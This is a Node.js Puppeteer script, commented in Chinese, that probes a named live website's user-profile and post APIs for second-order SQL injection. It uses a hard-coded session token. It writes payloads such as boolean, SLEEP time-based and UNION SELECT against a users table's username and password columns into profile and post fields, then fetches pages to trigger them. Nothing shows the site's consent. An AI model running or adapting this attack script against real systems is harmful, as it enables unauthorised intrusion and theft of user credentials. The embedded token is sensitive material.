const puppeteer = require('puppeteer-core');

(async () => {
  console.log('=== 二次SQL注入验证 ===\n');
  
  const executablePath = '/snap/bin/chromium';
  
  try {
    const browser = await puppeteer.launch({
      executablePath,
      headless: true,
      args: ['--no-sandbox', '--disable-setuid-sandbox', '--disable-dev-shm-usage', '--disable-gpu']
    });
    
    const page = await browser.newPage();
    
    const TOKEN = 'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJqaWFuZ2h1IiwiYXVkIjoiYXBwIiwiaWF0IjoxNzczMjE5MDY2LCJuYmYiOjE3NzMyMTkwNjYsImV4cCI6MTc3MzgyMzg2NiwidWlkIjo4ODg4fQ.jJHbt5uq3GPt4wa03JzhQKoEWkAlZGayN8Vrp-kssgY';
    
    console.log('[步骤1] 登录并保存原始数据...\n');
    
    await page.goto('https://www.baimaojianghu.com');
    await page.evaluate((token) => {
      localStorage.setItem('token', token);
    }, TOKEN);
    
    const originalProfile = await page.evaluate(async () => {
      const res = await fetch('https://jhapi.baimaojianghu.com/index.php/index/user/profile', {
        headers: { 'token': localStorage.getItem('token') }
      });
      return await res.json();
    });
    
    const originalAvatar = originalProfile.data.avatar;
    const originalIntro = originalProfile.data.introduction;
    
    console.log(`原始头像: ${originalAvatar}`);
    console.log(`原始简介: ${originalIntro}\n`);
    
    // SQL注入测试向量
    const sqlTests = [
      {
        field: 'avatar',
        payload: "' OR 1=1--",
        desc: '布尔盲注 - OR 1=1',
        test: 'profile'
      },
      {
        field: 'avatar',
        payload: "' AND SLEEP(5)--",
        desc: '时间盲注 - SLEEP 5秒',
        test: 'profile'
      },
      {
        field: 'avatar',
        payload: "1' UNION SELECT NULL,username,password,NULL FROM users--",
        desc: 'UNION注入 - 尝试获取用户表',
        test: 'profile'
      },
      {
        field: 'introduction',
        payload: "' OR '1'='1",
        desc: '简介字段 - 布尔注入',
        test: 'profile'
      },
      {
        field: 'nickname',
        payload: "admin'--",
        desc: '昵称字段 - 注释注入',
        test: 'profile'
      }
    ];
    
    console.log('[步骤2] 注入SQL Payload并测试触发...\n');
    
    for (const test of sqlTests) {
      console.log(`\n测试: ${test.desc}`);
      console.log(`字段: ${test.field}`);
      console.log(`Payload: ${test.payload}`);
      console.log('---');
      
      // 注入Payload
      const updateData = {};
      updateData[test.field] = test.payload;
      
      const updateResult = await page.evaluate(async (data) => {
        const res = await fetch('https://jhapi.baimaojianghu.com/index.php/index/user/update', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'token': localStorage.getItem('token')
          },
          body: JSON.stringify(data)
        });
        return await res.json();
      }, updateData);
      
      if (updateResult.code !== 0) {
        console.log(`✗ 注入失败: ${updateResult.msg}`);
        continue;
      }
      
      console.log('✓ Payload已注入');
      
      // 测试1: 获取用户资料（可能触发SQL注入）
      console.log('\n触发测试1: 获取用户资料...');
      
      const startTime = Date.now();
      
      const profileResult = await page.evaluate(async () => {
        try {
          const res = await fetch('https://jhapi.baimaojianghu.com/index.php/index/user/profile', {
            headers: { 'token': localStorage.getItem('token') }
          });
          return await res.json();
        } catch (e) {
          return { error: e.message };
        }
      });
      
      const elapsed = Date.now() - startTime;
      
      if (profileResult.error) {
        console.log(`🚨 请求异常: ${profileResult.error}`);
        console.log('⚠️ 可能触发了SQL错误');
      } else if (elapsed > 4000) {
        console.log(`🚨 响应延迟: ${elapsed}ms`);
        console.log('⚠️ 可能触发了时间盲注（SLEEP）');
      } else if (profileResult.code === 0) {
        console.log(`✓ 正常响应 (${elapsed}ms)`);
        
        // 检查返回数据是否异常
        const data = profileResult.data;
        
        if (data && typeof data === 'object') {
          // 检查是否返回了额外的字段（UNION注入）
          const fields = Object.keys(data);
          if (fields.length > 20) {
            console.log('🚨 返回字段数量异常！');
            console.log(`字段数: ${fields.length}`);
            console.log('⚠️ 可能触发了UNION注入');
          }
          
          // 检查是否返回了多条记录
          if (Array.isArray(data)) {
            console.log('🚨 返回了数组而不是对象！');
            console.log(`记录数: ${data.length}`);
            console.log('⚠️ 可能触发了SQL注入');
          }
        }
      } else {
        console.log(`✗ 错误响应: ${profileResult.msg}`);
      }
      
      // 测试2: 获取用户列表（可能触发SQL注入）
      console.log('\n触发测试2: 搜索用户...');
      
      const searchResult = await page.evaluate(async () => {
        try {
          const res = await fetch('https://jhapi.baimaojianghu.com/index.php/index/user/search?keyword=test', {
            headers: { 'token': localStorage.getItem('token') }
          });
          return await res.json();
        } catch (e) {
          return { error: e.message };
        }
      });
      
      if (searchResult.error) {
        console.log(`🚨 请求异常: ${searchResult.error}`);
      } else if (searchResult.code === 0) {
        console.log('✓ 搜索正常');
      } else {
        console.log(`✗ 搜索失败: ${searchResult.msg}`);
      }
      
      // 测试3: 查看其他用户资料（可能触发SQL注入）
      console.log('\n触发测试3: 查看其他用户资料...');
      
      const otherUserResult = await page.evaluate(async () => {
        try {
          const res = await fetch('https://jhapi.baimaojianghu.com/index.php/index/user/profile?user_id=8888', {
            headers: { 'token': localStorage.getItem('token') }
          });
          return await res.json();
        } catch (e) {
          return { error: e.message };
        }
      });
      
      if (otherUserResult.error) {
        console.log(`🚨 请求异常: ${otherUserResult.error}`);
      } else if (otherUserResult.code === 0) {
        console.log('✓ 查看正常');
        
        // 检查返回的数据
        if (otherUserResult.data) {
          const avatar = otherUserResult.data.avatar;
          const intro = otherUserResult.data.introduction;
          
          console.log(`  头像: ${avatar ? avatar.substring(0, 50) : 'null'}`);
          console.log(`  简介: ${intro ? intro.substring(0, 50) : 'null'}`);
          
          // 检查是否返回了SQL错误信息
          if (avatar && (avatar.includes('SQL') || avatar.includes('mysql') || avatar.includes('error'))) {
            console.log('🚨 头像字段包含SQL错误信息！');
            console.log('⚠️ 确认存在SQL注入漏洞！');
          }
        }
      } else {
        console.log(`✗ 查看失败: ${otherUserResult.msg}`);
      }
      
      // 还原字段
      const restoreData = {};
      if (test.field === 'avatar') {
        restoreData.avatar = originalAvatar;
      } else if (test.field === 'introduction') {
        restoreData.introduction = originalIntro;
      } else if (test.field === 'nickname') {
        restoreData.nickname = originalProfile.data.nickname;
      }
      
      await page.evaluate(async (data) => {
        await fetch('https://jhapi.baimaojianghu.com/index.php/index/user/update', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'token': localStorage.getItem('token')
          },
          body: JSON.stringify(data)
        });
      }, restoreData);
      
      console.log('✓ 字段已还原');
      
      // 等待一下，避免请求过快
      await new Promise(resolve => setTimeout(resolve, 2000));
    }
    
    // 额外测试：尝试通过帖子标题注入
    console.log('\n\n[步骤3] 测试帖子字段SQL注入...\n');
    
    const postSqlTests = [
      {
        title: "测试' OR '1'='1",
        content: '正常内容',
        desc: '标题字段布尔注入'
      },
      {
        title: '正常标题',
        content: "内容' UNION SELECT NULL,NULL,NULL--",
        desc: '内容字段UNION注入'
      }
    ];
    
    for (const test of postSqlTests) {
      console.log(`\n测试: ${test.desc}`);
      console.log(`标题: ${test.title}`);
      console.log('---');
      
      const createResult = await page.evaluate(async (data) => {
        const res = await fetch('https://jhapi.baimaojianghu.com/index.php/index/post/create', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'token': localStorage.getItem('token')
          },
          body: JSON.stringify({
            title: data.title,
            content: data.content,
            type: 'tech',
            list_section: 'tech'
          })
        });
        return await res.json();
      }, test);
      
      if (createResult.code === 0) {
        const postId = createResult.data.id;
        console.log(`✓ 帖子创建成功: ID=${postId}`);
        
        // 尝试获取帖子详情
        const detailResult = await page.evaluate(async (id) => {
          const res = await fetch(`https://jhapi.baimaojianghu.com/index.php/index/post/detail?id=${id}`, {
            headers: { 'token': localStorage.getItem('token') }
          });
          return await res.json();
        }, postId);
        
        if (detailResult.error || (detailResult.data && detailResult.data.title && detailResult.data.title.includes('SQL'))) {
          console.log('🚨 可能触发了SQL注入！');
        } else {
          console.log('✓ 未检测到SQL注入');
        }
        
        // 删除测试帖子
        await page.evaluate(async (id) => {
          await fetch('https://jhapi.baimaojianghu.com/index.php/index/post/delete', {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
              'token': localStorage.getItem('token')
            },
            body: JSON.stringify({ id: id })
          });
        }, postId);
        
        console.log('✓ 测试帖子已删除');
      } else {
        console.log(`✗ 创建失败: ${createResult.msg}`);
      }
    }
    
    await browser.close();
    
    console.log('\n\n=== 验证完成 ===');
    
  } catch (error) {
    console.error('\n✗ 验证失败:', error.message);
    process.exit(1);
  }
})();
